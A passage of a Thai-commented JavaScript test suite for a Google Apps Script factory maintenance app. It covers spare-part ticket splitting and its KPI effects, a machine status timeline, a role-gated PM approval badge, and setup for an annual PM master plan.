   เคสจริง: อะไหล่เสีย → ช่างเปลี่ยนของทดแทน → เครื่องเดินได้ใน 5 นาที
   แต่ของที่ถอดออกต้องส่งร้านนอกหลายสัปดาห์

   ถ้าใช้ใบเดิม ใบนั้นต้องเปิดค้างรอของกลับมา แล้วตัวเลขอัตโนมัติเพี้ยนทั้งชุด
   ทางออกคือสองใบ: ใบเครื่องจบที่ตอนซ่อมเสร็จ · ใบอะไหล่แยกไปตามของเอง
   เทสต์ชุดนี้กันสามอย่าง: ตัวเลขไม่รอของ · server บังคับลำดับให้ถูก · หน้าจอเรียก API ที่มีจริง */
{
  const gas = fs.readFileSync("gas/Code.gs", "utf8");
  const app = fs.readFileSync("gas/app.html", "utf8");
  const PART = (gas.match(/var WORK_PART = '([^']+)'/) || [])[1];
  assert.ok(PART && PART.indexOf("อะไหล่") > -1, "ต้องมีลักษณะงานของใบอะไหล่ใน Code.gs");
  assert.ok(app.includes(`const PART_WORK = "${PART}"`),
    "ชื่อลักษณะงานสองฝั่งต้องตรงกัน ไม่งั้นการกรองเวลาที่หน้าจอกับ server จะคนละเรื่อง");

  // ── 1) ใบอะไหล่ไม่ใช่ "เครื่องหยุด" และไม่ลาก MTTR ของทั้งโรงงาน ──
  const part = { ticket_id: "MT-9", work_type: PART, machine_name: "", status: STATUS.DONE,
                 created_at: "2026-11-01T08:00:00.000Z", completed_at: "2026-11-15T08:00:00.000Z" };
  const fix  = { ticket_id: "MT-8", work_type: "งานเครื่องจักร", machine_name: "EXT 1",
                 machine_down: "หยุดเดิน", status: STATUS.DONE,
                 created_at: "2026-11-16T08:00:00.000Z", completed_at: "2026-11-16T08:05:00.000Z" };

  /* ทะเบียนว่าง = กติกาเดิมนับทุกใบที่มีเวลา ซึ่งเป็นกรณีที่ใบอะไหล่จะหลุดเข้าไปได้
     ใบอะไหล่ต้องยังถูกตัดออกให้ได้แม้ตอนนั้น */
  sandbox.setMachines([]);
  assert.strictEqual(isProductionStop(part), false,
    "ใบอะไหล่ห้ามถูกนับเป็นเครื่องหยุด แม้ทะเบียนเครื่องจักรยังโหลดไม่เสร็จ");
  assert.strictEqual(isProductionStop(fix), true,
    "ใบเครื่องต้องยังนับได้ตามปกติเมื่อทะเบียนว่าง (พฤติกรรมเดิม)");

  const k = kpiSummary([part, fix], 72);
  assert.strictEqual(k.total, 2, "ใบอะไหล่ยังเป็นงานที่ต้องตาม ไม่ใช่หายไปจากระบบ");
  assert.strictEqual(Math.round(k.mttr * 60), 5,
    "MTTR ต้องคิดจากใบเครื่อง 5 นาที ไม่ใช่ 14 วันของใบอะไหล่ที่รอของ");
  assert.ok(k.downtime < 1, "เวลาหยุดเครื่องต้องไม่รวมเวลารอของจากร้านนอก");
  sandbox.setMachines([]);

  // ── 2) server: ลำดับและกติกาที่กันไม่ให้ตัวเลขเพี้ยนกลับมา ──
  const fn = gas.slice(gas.indexOf("function apiPartOut"),
                       gas.indexOf("function updateTicketInternal_"));
  assert.ok(fn.length > 500, "ต้องมี apiPartOut");
  assert.ok(/if \(!src\.completed_at\)/.test(fn),
    "ต้องบังคับให้ใบเครื่องกดซ่อมเสร็จก่อน — แยกก่อนปิด = เวลาหยุดเครื่องยังค้างอยู่ดี");
  assert.ok(/work_type: WORK_PART/.test(fn) && /machine_name: '',/.test(fn),
    "ใบอะไหล่ต้องไม่มีชื่อเครื่อง ไม่งั้นกลับไปนับสถิติเครื่องซ้ำอีกครั้ง");
  assert.ok(/related_id: from/.test(fn), "ใบใหม่ต้องจำใบต้นทาง") ;
  assert.ok(/status: STATUS_OUT/.test(fn) && /vendor: vendor/.test(fn),
    "ต้องส่งของออกผ่านทางเดิม (apiUpdateTicket) เพื่อให้ได้ Audit และการประทับเวลาเหมือนใบอื่น");
  assert.ok(/แยกเคสอะไหล่ไปแล้วที่ใบ/.test(fn), "แยกซ้ำใบเดิมไม่ได้ (ยอดค่าซ่อมภายนอกจะถูกนับซ้ำ)");
  assert.ok(/addMissingCols_\(SHEET_MAIN, HEADERS\)/.test(fn),
    "ชีตเก่าต้องได้คอลัมน์เอง ไม่ต้องรอ upgradeSheet — appendTicket_ เขียนตามหัวของชีตจริง");
  assert.ok(gas.includes("related_id: 'ใบต้นทาง'"), "ต้องมีคอลัมน์ใบต้นทางใน FIELD_MAP");

  // ── 3) หน้าจอ: ปุ่มต้องเรียก API ที่มีจริง และขึ้นเฉพาะใบที่ซ่อมเสร็จแล้ว ──
  assert.ok(/function splitPartCase\(id\)/.test(app),
    "ปุ่มแยกเคสต้องเรียก API ที่มีจริง ไม่เปิดใบจากหน้าเว็บเอง");
  assert.ok(app.includes('data-act="partout"') && app.includes('b.dataset.act === "partout"'),
    "ปุ่มต้องผูกกับตัวจัดการจริง ไม่งั้นกดแล้วไม่มีอะไรเกิดขึ้น");
  assert.ok(/if \(isUnlocked\(\) && t\.completed_at && t\.status !== STATUS\.CANCEL/.test(app),
    "กล่องแยกเคสต้องขึ้นเฉพาะใบที่ซ่อมเสร็จแล้ว และไม่ขึ้นกับใบที่ยกเลิก");
  assert.ok(app.includes('row("มาจากใบซ่อมเครื่อง"'), "ใบอะไหล่ต้องบอกได้ว่ามาจากใบไหน");
}

/* ═══ เมนู "ไทม์ไลน์เครื่องจักร" — แถบสถานะเดิน/หยุด + เหตุการณ์ของเครื่องเดียว ═══
   server: tlStatus_ (แถบ/สรุป) · apiTimeline (ส่งแถบเป็นข้อความเวลาโซนสคริปต์ + แถวสถานะ)
   client: เมนู/หน้า/ล็อกอิน · paintMtl วาดแถบตามสัดส่วนเวลา และ escape ข้อความ */
{
  const g = {};
  const code = fs.readFileSync("gas/Code.gs", "utf8");
  vm.runInNewContext(code, g);
  const D = (m, d, h) => new Date(2025, m - 1, d, h || 0, 0, 0);
  const p2 = (n) => String(n).padStart(2, "0");
  Object.assign(g, {
    Logger: { log: () => {} }, requireAuth_: () => ({ name: "ช่าง", role: "TECH" }),
    canonical_: (n) => String(n || "").trim(),
    Session: { getScriptTimeZone: () => "Asia/Bangkok" },
    Utilities: { formatDate: (d, tz, f) => `${d.getFullYear()}-${p2(d.getMonth() + 1)}-${p2(d.getDate())}` + (f.includes("HH") ? ` ${p2(d.getHours())}:${p2(d.getMinutes())}` : "") },
    rowsToObjects_: () => [], pmRows_: () => ({ rows: [], head: [] }), readCheckRange_: () => [], paramDefs_: () => ({})
  });
  const rows = [["เวลาบันทึก", "เครื่องจักร", "สถานะ", "เวลาที่เกิดจริง", "สาเหตุ/อาการ", "ผู้บันทึก"],
    [D(3, 1), "M", "เดินปกติ", D(3, 1), "", "ก"],
    [D(3, 2), "N", "หยุดเสีย", D(3, 2), "เครื่องอื่น", "ข"],                       // ต้องไม่ปนเข้า M
    [D(3, 4), "M", "เดินปกติ", D(3, 4), "", "ก"],                                  // ซ้ำสถานะเดิม → แถบต้องไม่แตกเป็นสองท่อน
    [D(3, 5, 8), "M", "หยุดเสีย", D(3, 5, 8), "ฮีตเตอร์ <ขาด>", "ช่างชล"],
    [D(3, 5, 20), "M", "เดินปกติ", D(3, 5, 20), "", "ช่างชล"],
    [D(3, 10), "M", "หยุดตามแผน PM", D(3, 10), "PM", "ก"],
    [D(3, 11), "M", "เดินปกติ", D(3, 11), "", "ก"],
    [D(3, 1), "Q", "เดินปกติ", D(3, 1), "", "ก"], [D(3, 5), "Q", "หยุดเสีย", D(3, 5), "", "ก"],
    [D(3, 6), "Q", "หยุดเสีย", D(3, 6), "แก้สาเหตุ", "ก"], [D(3, 7), "Q", "เดินปกติ", D(3, 7), "", "ก"]];
  g.mstatusSheet_ = () => ({ getLastRow: () => rows.length, getDataRange: () => ({ getValues: () => rows.map((r) => r.slice()) }) });
  const J = (v) => JSON.parse(JSON.stringify(v));

  // แถบ: เรียงตามเวลา · ซ้ำสถานะเดิมรวมเป็นท่อนเดียว · ไม่ปนเครื่องอื่น
  const r1 = J(g.tlStatus_("M", D(3, 3), D(3, 12)));
  assert.deepStrictEqual(r1.bands.map((b) => b.status), ["เดินปกติ", "หยุดเสีย", "เดินปกติ", "หยุดตามแผน PM", "เดินปกติ"], "ท่อนเดินที่ซ้ำกันต้องรวมกัน (3/3→3/5 08:00 ท่อนเดียว)");
  assert.deepStrictEqual([r1.bands[1].e - r1.bands[1].s, r1.bands[3].e - r1.bands[3].s], [12 * 36e5, 24 * 36e5], "หยุดเสีย 12 ชม. · PM 24 ชม.");
  // สรุป: Availability หักเฉพาะหยุดเสีย · หาร "ช่วงที่มีบันทึก" · เสีย 1 ครั้ง
  assert.deepStrictEqual(r1.stats, { hoursKnown: 216, hoursWindow: 216, hoursDown: 12, hoursPlan: 24, hoursProd: 0, breakdowns: 1, availability: 94.4 });
  assert.ok(r1.events.every((e) => e.machine === "M") && r1.events.length === 5, "เหตุการณ์ในช่วง = 5 แถวของ M ไม่ปนเครื่อง N");
  // ช่วงที่ขอเริ่มก่อนบันทึกแรก: ส่วนก่อนหน้า = "ไม่รู้" ไม่วาด ไม่นับในตัวหาร
  const r2 = J(g.tlStatus_("M", D(2, 20), D(3, 2)));
  assert.deepStrictEqual([r2.stats.hoursKnown, r2.stats.hoursWindow, r2.bands.length], [24, 10 * 24, 1], "ก่อนบันทึกแรก = ไม่รู้ (20 ก.พ.→2 มี.ค. 2025 = 10 วัน บันทึกเริ่ม 1 มี.ค. = รู้ 24 ชม.)");
  // บันทึกหยุดเสียซ้ำสองแถวติดกัน (แก้สาเหตุ) = เสียครั้งเดียว ไม่ใช่สองครั้ง
  const rq = J(g.tlStatus_("Q", D(3, 1), D(3, 8)));
  assert.deepStrictEqual([rq.stats.breakdowns, rq.stats.hoursDown, rq.bands.map((b) => b.status)], [1, 48, ["เดินปกติ", "หยุดเสีย", "เดินปกติ"]], "หยุดเสียต่อเนื่องนับครั้งเดียว");
  // ช่วงว่าง/กลับหัว/ไม่มีเครื่องนี้ → ไม่มีแถบ ไม่ throw
  assert.deepStrictEqual(J(g.tlStatus_("M", D(3, 5), D(3, 5))), { bands: [], events: [], stats: null });
  assert.strictEqual(g.tlStatus_("ไม่มีเครื่องนี้", D(3, 1), D(3, 12)).stats, null);

  // apiTimeline: แถบเป็นข้อความเวลา (ไม่ใช่ epoch) + แถวสถานะบนแกนเวลา + ตัวเลขสรุป
  const T = J(g.apiTimeline("t", "M", "2025-03-03", "2025-03-12"));
  assert.deepStrictEqual(T.bands[1], { s: "2025-03-05 08:00", e: "2025-03-05 20:00", status: "หยุดเสีย" });
  assert.strictEqual(T.bands[0].s, "2025-03-03 00:00");
  assert.strictEqual(T.stats.breakdowns, 1);
  const st = T.events.filter((e) => e.kind === "status");
  assert.deepStrictEqual(st.map((e) => [e.at.slice(5), e.title, e.bad]), [["03-11 00:00", "สถานะเครื่อง: เดินปกติ", false], ["03-10 00:00", "สถานะเครื่อง: หยุดตามแผน PM", false], ["03-05 20:00", "สถานะเครื่อง: เดินปกติ", false], ["03-05 08:00", "สถานะเครื่อง: หยุดเสีย", true], ["03-04 00:00", "สถานะเครื่อง: เดินปกติ", false]], "แถวสถานะเรียงใหม่→เก่า");
  const down = st.find((e) => e.title.endsWith("หยุดเสีย"));
  assert.ok(down.bad && down.detail === "ฮีตเตอร์ <ขาด> · ช่างชล" && down.at === "2025-03-05 08:00", "หยุดเสีย = แถวแดง มีสาเหตุและผู้บันทึก");
  assert.ok(T.events.every((e, i, a) => !i || a[i - 1].at >= e.at), "เรียงใหม่ → เก่า");
  // ชีตสถานะพัง/ว่าง ต้องไม่ทำให้ไทม์ไลน์ทั้งหน้าใช้ไม่ได้
  g.mstatusSheet_ = () => { throw new Error("no sheet"); };
  const T2 = J(g.apiTimeline("t", "M", "2025-03-03", "2025-03-12"));
  assert.deepStrictEqual([T2.bands, T2.stats], [[], null]);

  // ── ฝั่งหน้าเว็บ ──
  const app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8"), css = fs.readFileSync("gas/styles.html", "utf8");
  assert.ok(/<button[^>]*needs-login[^>]*data-tab="mtl"/.test(idx) && /id="tab-mtl"/.test(idx), "เมนูซ่อมตอนยังไม่ล็อกอิน + มีหน้า");
  ["mtlMachine", "mtlFrom", "mtlTo", "mtlGo", "mtlRange", "mtlMsg", "mtlSummary", "mtlBand", "mtlChips", "mtlBody"].forEach((id) =>
    assert.strictEqual(idx.split(`id="${id}"`).length, 2, id + " ต้องมีหนึ่งตัว (ห้ามซ้ำกับ #tl* ของ popup)"));
  assert.ok(/NEED_LOGIN = \[[^\]]*"mtl"/.test(app) && /mtl:\s+\["ไทม์ไลน์เครื่องจักร"/.test(app) && app.includes('if (name === "mtl") openMtlTab();'));
  assert.ok(app.includes('gsAuth("apiTimeline", machine, from, to)'), "หน้าใหม่ต้องส่ง token ผ่าน gsAuth");
  assert.ok(css.includes(".mtl-bar") && css.includes(".mtl-seg"));
  assert.ok(/\$\("#mtlBody"\)\.addEventListener\("click"/.test(app) && app.includes("tlRowsHtml(rows)"), "แถวใบแจ้งซ่อมกด 'เปิดใบ' ได้ และ popup ใช้ตัววาดแถวร่วมกัน");

  const src = app.slice(app.indexOf("const TL_KIND = {"), app.indexOf("const SUB_TABS = ["));
  const els = {};
  const ctx = {
    $: (s) => (els[s] ||= { innerHTML: "", textContent: "", value: "", disabled: false, dataset: {} }), $$: () => [],
    esc: (s) => String(s ?? "").replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" })[c]),
    tt: (th) => th, thDay: (d) => "จ. " + d, ymd: (d) => d, MACHINES: [], ME: {}, gsAuth: async () => ({}),
    statCard: (c) => `[${c.label}|${c.num}|${c.sub || ""}]`,
    msLook: (s) => ({ edge: "E" + s.length, short: s }),
    MS_RUN: "เดินปกติ", MS_STOP: "หยุดเสีย", MS_PLAN: "หยุดตามแผน PM", MS_PROD: "หยุดตามแผนผลิต"
  };
  vm.createContext(ctx);
  vm.runInContext(src + "\nthis.api = { wallMs, paintMtl, loadMtl, getData: () => mtlData, setData: (d) => { mtlData = d; mtlHide = {}; }, hide: (k) => { mtlHide[k] = true; }, TL_KIND };", ctx);
  const A = ctx.api;
  assert.strictEqual(A.wallMs("2025-03-05 08:30") - A.wallMs("2025-03-05 00:00"), 8.5 * 36e5, "wallMs เป็นนาฬิกาติดฝาผนัง ไม่ขึ้นกับโซนเบราว์เซอร์");
  assert.ok(Number.isNaN(A.wallMs("")) && Number.isNaN(A.wallMs("x")));
  assert.ok(A.TL_KIND.status, "ชนิดเหตุการณ์ 'สถานะเครื่อง' ต้องมีในชิป");

  A.setData(T);
  A.paintMtl();
  assert.ok(els["#mtlSummary"].innerHTML.includes("[Availability|95%|") && els["#mtlSummary"].innerHTML.includes("[หยุดเสีย|12 ชม.|เสีย 1 ครั้ง]") && els["#mtlSummary"].innerHTML.includes("[หยุดตามแผน|24 ชม.|"), els["#mtlSummary"].innerHTML);
  const band = els["#mtlBand"].innerHTML;
  assert.strictEqual((band.match(/class="mtl-seg"/g) || []).length, 5, "ห้าท่อน");
  assert.ok(band.includes('style="left:0%;width:23.33') && band.includes("background:E8"), "ท่อนแรกเริ่ม 0% กว้าง 56/240 ชม. ของช่วง 10 วัน · สีมาจาก msLook");
  assert.ok(!band.includes("<ขาด>") && els["#mtlBody"].innerHTML.includes("ฮีตเตอร์ &lt;ขาด&gt;"), "escape ข้อความจากชีต");
  assert.ok(els["#mtlBody"].innerHTML.includes("สถานะเครื่อง: หยุดเสีย") && els["#mtlBody"].innerHTML.includes("tl-row bad"), "แถวสถานะอยู่ในรายการ");
  // จุดเหตุการณ์: เฉพาะ "แจ้งซ่อม" ของใบ (ไม่ใช่เริ่มซ่อม/ซ่อมเสร็จ) · แถวสถานะไม่ขึ้นเป็นจุด
  A.setData({ machine: "M", from: "2025-03-03", to: "2025-03-12", bands: [], stats: null, events: [
    { at: "2025-03-06 10:00", kind: "ticket", title: "แจ้งซ่อม MT-1", detail: "", ref: "MT-1", bad: false },
    { at: "2025-03-06 11:00", kind: "ticket", title: "เริ่มซ่อม MT-1", detail: "", ref: "MT-1", bad: false },
    { at: "2025-03-07 09:00", kind: "pm", title: "ทำ PM เสร็จ: x", detail: "", ref: "", bad: false },
    { at: "2025-03-07 09:30", kind: "status", title: "สถานะเครื่อง: เดินปกติ", detail: "", ref: "", bad: false }] });
  A.paintMtl();
  assert.strictEqual((els["#mtlBand"].innerHTML.match(/class="mtl-mark"/g) || []).length, 2, "จุด = แจ้งซ่อม 1 + PM 1");
  assert.ok(els["#mtlSummary"].innerHTML.includes("[Availability|-|ยังไม่มีบันทึกสถานะ]") && els["#mtlSummary"].innerHTML.includes("[ใบแจ้งซ่อม|1|"), "ไม่มีบันทึกสถานะ = '-' ไม่ใช่ 100%");
  assert.ok(els["#mtlBody"].innerHTML.includes('data-tl-open="MT-1"'));
  // ซ่อนชนิด: แถวและชิปตามกัน · ชนิดที่ไม่มีเหตุการณ์กดไม่ได้
  A.hide("ticket");
  A.paintMtl();
  assert.ok(!els["#mtlBody"].innerHTML.includes("MT-1") && els["#mtlBody"].innerHTML.includes("ทำ PM เสร็จ"));
  assert.ok(/data-mtl-kind="check"\s+disabled/.test(els["#mtlChips"].innerHTML) && !/data-mtl-kind="pm"\s+disabled/.test(els["#mtlChips"].innerHTML));
  // คำตอบเก่ามาช้ากว่า: เปลี่ยนเครื่อง/วันที่ระหว่างรอ → ต้องไม่วาดทับของใหม่
  PENDING.push((async () => {
    const waits = [];
    ["#mtlMachine", "#mtlFrom", "#mtlTo", "#mtlGo", "#mtlMsg"].forEach((k) => ctx.$(k));   // $ สร้างองค์ประกอบจำลองเมื่อถูกเรียกครั้งแรก
    ctx.gsAuth = (fn, m) => new Promise((ok) => waits.push(() => ok({ machine: m, from: "2025-03-01", to: "2025-03-02", events: [], bands: [], stats: null })));
    els["#mtlMachine"].value = "A"; els["#mtlFrom"].value = "2025-03-01"; els["#mtlTo"].value = "2025-03-02";
    const first = A.loadMtl();
    els["#mtlMachine"].value = "B";
    const second = A.loadMtl();
    waits[1](); await second;
    waits[0](); await first;
    assert.strictEqual(A.getData().machine, "B", "คำตอบของ A ที่มาช้า ห้ามทับ B");
    assert.strictEqual(els["#mtlGo"].disabled, false, "ปุ่มต้องกลับมากดได้");
    els["#mtlMachine"].value = "";
    await A.loadMtl();
    assert.ok(els["#mtlMsg"].textContent.includes("เลือกเครื่องจักรก่อน"), "ไม่เลือกเครื่อง = บอก ไม่ยิง API");
    els["#mtlMachine"].value = "A"; els["#mtlFrom"].value = "2025-03-09"; els["#mtlTo"].value = "2025-03-01";
    const n = waits.length;
    await A.loadMtl();
    assert.ok(waits.length === n && els["#mtlMsg"].textContent.includes("วันที่เริ่มต้อง"), "ช่วงกลับหัวต้องไม่ยิง API");
  })());
}

/* ═══ ป้ายส้มที่เมนู PM: คำขอเลื่อนแผนที่รอผู้จัดการ — รู้ตั้งแต่ล็อกอิน ไม่ต้องเปิดหน้า PM ก่อน ═══ */
{
  const app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8");
  assert.ok(/<button[^>]*id="navPmBtn"[\s\S]*?id="navPmPend"[\s\S]*?<\/button>/.test(idx), "ป้ายต้องอยู่ในปุ่มเมนู PM");
  assert.ok(/function renderPmPending\(\) \{\s*pmPendBadge\(\);/.test(app), "วาดคิวทีไร ป้ายต้องตามตัวเลขล่าสุด (อนุมัติ/ตีกลับแล้วลดลง)");
  assert.ok(/function engNav\(\) \{\s*pmPendNav\(\);/.test(app), "ล็อกอิน/ออกจากระบบต้องรีเฟรชป้าย");

  const src = app.slice(app.indexOf("const RANK_OF"), app.indexOf("const ROLE_LABEL")) + app.slice(app.indexOf("let pmPendPf = false;"), app.indexOf("function engNav() {"));
  const pill = { textContent: "", cls: new Set(["zero"]), classList: { toggle(c, on) { on ? pill.cls.add(c) : pill.cls.delete(c); } } };
  const calls = [];
  const ctx = { $: (s) => (s === "#navPmPend" ? pill : null), ME: null, TV_URL: "", pmCal: { pending: [], pendingTotal: 0, canApprove: false },
    gsAuth: (fn, y, m) => { calls.push([fn, y, m]); return Promise.resolve(ctx.reply); }, reply: null };
  vm.createContext(ctx);
  vm.runInContext(src + "\nthis.api = { pmPendNav, pmPendBadge };", ctx);
  const A = ctx.api, tick = () => new Promise((r) => setImmediate(r));
  PENDING.push((async () => {
    // ADMIN: ดึงคิวเงียบ ๆ ครั้งเดียว → ป้ายขึ้นตามจำนวนที่ server บอก
    ctx.ME = { role: "ADMIN" };
    ctx.reply = { canApprove: true, pending: [{ id: "a" }], pendingTotal: 3 };
    A.pmPendNav(); A.pmPendNav();
    await tick();
    assert.strictEqual(calls.length, 1, "ดึงครั้งเดียว ไม่ยิงซ้ำทุกครั้งที่ engNav ถูกเรียก");
    assert.deepStrictEqual([calls[0][0], pill.textContent, pill.cls.has("zero")], ["apiPmCalendar", 3, false]);
    // server บอกว่าอนุมัติไม่ได้ → ไม่โชว์ แม้ตัวเลขจะมี (เชื่อ server ไม่เชื่อบทบาทฝั่งหน้าจอ)
    ctx.pmCal.canApprove = false; A.pmPendBadge();
    assert.deepStrictEqual([pill.textContent, pill.cls.has("zero")], [0, true]);
    // ออกจากระบบ: ล้างป้าย + ล้างคิว แล้วล็อกอินใหม่ต้องดึงอีกครั้ง
    ctx.pmCal.canApprove = true; ctx.pmCal.pendingTotal = 3; A.pmPendBadge();
    ctx.ME = null; A.pmPendNav();
    assert.deepStrictEqual([pill.textContent, pill.cls.has("zero"), ctx.pmCal.pending.length], [0, true, 0]);
    ctx.ME = { role: "ADMIN" }; A.pmPendNav(); await tick();
    assert.strictEqual(calls.length, 2, "ล็อกอินใหม่ดึงใหม่");
    // หัวหน้า/ช่าง/ทีวี: ไม่ยิง API เลย
    ctx.ME = null; A.pmPendNav();                                  // ล้างธง "ดึงแล้ว" ก่อน ไม่งั้นทดสอบไม่ถึงเงื่อนไขบทบาท
    ctx.ME = { role: "LEAD" }; A.pmPendNav();
    ctx.ME = null; A.pmPendNav();
    ctx.ME = { role: "ADMIN" }; ctx.TV_URL = "x"; A.pmPendNav();
    await tick();
    assert.strictEqual(calls.length, 2, "ไม่ใช่ระดับ 3 หรือเป็นจอทีวี ห้ามดึง");
    // ผู้จัดการโรงงาน/รอง/ผู้จัดการแผนก = ผู้อนุมัติเหมือน ADMIN → ต้องเห็นป้ายคำขอที่รออยู่ด้วย
    for (const role of ["GM", "DGM", "DM"]) {
      ctx.TV_URL = ""; ctx.ME = null; A.pmPendNav();
      const before = calls.length;
      ctx.ME = { role }; ctx.reply = { canApprove: true, pending: [], pendingTotal: 2 }; A.pmPendNav(); await tick();
      assert.strictEqual(calls.length, before + 1, role + " ต้องดึงคิวรออนุมัติ");
      assert.deepStrictEqual([pill.textContent, pill.cls.has("zero")], [2, false], role + " เห็นป้ายจำนวนที่รอ");
    }
    ctx.ME = null; A.pmPendNav(); ctx.ME = { role: "GM" }; ctx.TV_URL = "x"; const b2 = calls.length; A.pmPendNav(); await tick();
    assert.strictEqual(calls.length, b2, "โหมดทีวีห้ามดึง แม้เป็น GM");
    ctx.TV_URL = ""; calls.length = 2;   /* คืนยอดให้ส่วนถัดไปนับต่อ */
    // ดึงล้ม → ลองใหม่ได้ครั้งหน้า (ไม่ค้างว่าดึงแล้ว)
    ctx.TV_URL = ""; ctx.ME = null; A.pmPendNav(); ctx.ME = { role: "ADMIN" };
    ctx.gsAuth = () => Promise.reject(new Error("x"));
    A.pmPendNav(); await tick(); await tick();
    ctx.gsAuth = (fn, y, m) => { calls.push([fn, y, m]); return Promise.resolve(ctx.reply); };
    A.pmPendNav(); await tick();
    assert.strictEqual(calls.length, 3, "ดึงล้มแล้วครั้งหน้าลองใหม่");
  })());
}


/* ═══ แผนแม่บท PM ประจำปี — ล็อกแล้วแก้ไม่ได้ · เลื่อนแล้ววันแม่บทเดิมยังอยู่ · ออดิทเห็นเทียบจริงรายครั้ง ═══ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  const H = gas.PMCAL_HEAD, at = (h) => H.indexOf(h);
  const dstr = (d) => { const p = (n) => String(n).padStart(2, "0"); return `${d.getFullYear()}-${p(d.getMonth() + 1)}-${p(d.getDate())}`; };
  const day = (v) => (v ? dstr(new Date(v)) : "");
  const mkSheet = (head, rows) => {
    const data = [head.slice()].concat(rows.map((r) => r.slice()));
    const calls = { append: 0, setCol: 0 };
    const sheet = {
      data, calls,
      getLastRow: () => data.length,
      getLastColumn: () => (data[0] || []).length,
      getDataRange: () => ({ getValues: () => data.map((r) => r.slice()) }),
      setFrozenRows: () => sheet,
      deleteRow: (n) => { data.splice(n - 1, 1); },
      getRange: (r, c, nr, nc) => ({
        getValues: () => data.slice(r - 1, r - 1 + (nr || 1)).map((row) => row.slice(c - 1, c - 1 + (nc || 1))),
        setValue(v) { data[r - 1][c - 1] = v; return this; },
        setValues(vs) {
          if (r === data.length + 1) calls.append++;
          if (c > 1 && vs[0].length === 1) calls.setCol++;
          vs.forEach((row, i) => { data[r - 1 + i] = data[r - 1 + i] || []; row.forEach((v, j) => { data[r - 1 + i][c - 1 + j] = v; }); });
          return this;
        },
        setFontWeight() { return this; }, setBackground() { return this; },
      }),
    };
    return sheet;
  };
  const USERS = { tech: { name: "ช่างชล", role: "TECH" }, lead: { name: "หัวหน้าเอ", role: "LEAD" }, boss: { name: "ผู้จัดการบี", role: "ADMIN" }, tv: { name: "จอ TV", role: "TV" } };
  let planRows = [], audits = [];
  Object.assign(gas, {
    Logger: { log: () => {} },
    canonical_: (v) => String(v || "").trim(),
    Session: { getScriptTimeZone: () => "Asia/Bangkok" },
    Utilities: { formatDate: (d, tz, f) => (f === "yyyy-MM-dd HH:mm" ? dstr(d) + " 00:00" : dstr(d)), formatString: (f, y, m) => `${y}-${String(m).padStart(2, "0")}` },
    SpreadsheetApp: { flush: () => {} },
    LockService: { getScriptLock: () => ({ waitLock: () => {}, releaseLock: () => {} }) },
    cfg_: (k, d) => d, clearCache: () => {}, holidaysOfMonth_: () => ({}),
    assertKnownMachine_: (m) => { if (String(m).trim() === "ผี") throw new Error("ไม่พบเครื่อง"); return String(m).trim(); },
    writeAudit_: (a, t) => audits.push(a + " | " + t),
    requireAuth_: (tk, min) => {
      const u = USERS[tk]; if (!u) throw new Error("ต้องเข้าสู่ระบบก่อน");
      if (min && (gas.RANK[u.role] || 0) < (gas.RANK[min] || 0)) throw new Error("บัญชีนี้ไม่มีสิทธิ์ทำรายการนี้");
      return u;
    },
    readSheet_: () => planRows,
  });
  const row = (o) => H.map((h) => (o[h] !== undefined ? o[h] : ""));
  const D = (s) => { const p = s.split("-"); return new Date(+p[0], +p[1] - 1, +p[2]); };
  const J2 = (x) => JSON.parse(JSON.stringify(x));
  let cal, ms;
  const setup = (rows, locked) => {
    cal = mkSheet(H, rows);
    ms = mkSheet(gas.PMMASTER_HEAD, locked || []);
    audits = [];
    gas.pmCalSheet_ = () => cal;
    gas.pmMasterSheet_ = (create) => ms;
  };
  const cell = (id, h) => cal.data.find((x, i) => i > 0 && x[at("รหัส")] === id)[at(h)];
  const plan = (m, t, cycle, last, extra) => Object.assign({ "เครื่องจักร": m, "งาน PM": t, "รอบ (วัน)": cycle, "ทำครั้งล่าสุด": last ? D(last) : "", "ผู้รับผิดชอบ": "ช่างชล", "ใช้งาน": "ใช่", "ประเภทงาน": "PM ตามรอบ", "ชั่วโมงที่วางแผน": 4 }, extra || {});

  // ── 0) ชีตเก่าที่ยังไม่มีคอลัมน์ master ต้องอ่านได้ ไม่พัง ──
  const OLD = H.slice(0, H.indexOf("วันที่ตามแผนแม่บท"));
  assert.strictEqual(gas.pmObj_(OLD.map(() => ""), gas.pmIdx_(OLD)).master, "", "ชีตเก่า → ไม่มีวันแม่บท");
  assert.deepStrictEqual(J2(H.slice(-2)), ["วันที่ตามแผนแม่บท", "ความถี่แผนแม่บท"], "คอลัมน์ใหม่ต้องต่อท้ายเสมอ ห้ามขยับคอลัมน์เดิม");

  // ── 1) ตัวอย่างข้อมูลปี 2027 ──
  planRows = [
    plan("M1", "ตรวจเกียร์", 90, "2026-10-01"),                 // รอบ 90 → 2027-03-30, 06-28, 09-26, 12-25
    plan("M2", "ล้างฟิลเตอร์", 100),                           // มีครั้ง 2027-02-01 อยู่แล้ว (เลื่อนไป 02-08) → นับต่อจากนั้น
    plan("M3", "เช็คชีต", 3),                                  // รอบสั้นเกิน → ข้าม
    plan("ผี", "งานเครื่องไม่มีจริง", 30),                     // ไม่ตรงทะเบียน → ข้าม
    plan("M4", "ไม่มีรอบ", 0),
  ];
  const seed = () => [
    row({ "รหัส": "PM-1", "เครื่องจักร": "M1", "งาน PM": "ตรวจเกียร์", "วันที่วางแผน": D("2027-03-30"), "สถานะ": "วางแผนไว้", "ชั่วโมงที่วางแผน": 4 }),
    row({ "รหัส": "PM-2", "เครื่องจักร": "M2", "งาน PM": "ล้างฟิลเตอร์", "วันที่วางแผน": D("2027-02-01"), "สถานะ": "เลื่อน", "เหตุผลที่เลื่อน": "สายผลิตไม่หยุด", "ชั่วโมงที่วางแผน": 4 }),
    row({ "รหัส": "PM-3", "เครื่องจักร": "M2", "งาน PM": "ล้างฟิลเตอร์", "วันที่วางแผน": D("2027-02-08"), "สถานะ": "วางแผนไว้", "ชดเชยจากวันที่": D("2027-02-01"), "ชั่วโมงที่วางแผน": 4 }),
    row({ "รหัส": "PM-4", "เครื่องจักร": "M1", "งาน PM": "ตรวจเกียร์", "วันที่วางแผน": D("2026-12-30"), "สถานะ": "เสร็จแล้ว", "วันที่ทำจริง": D("2026-12-30") }),
  ];
  setup(seed());
  const pv = gas.apiPmMasterPreview("lead", 2027);
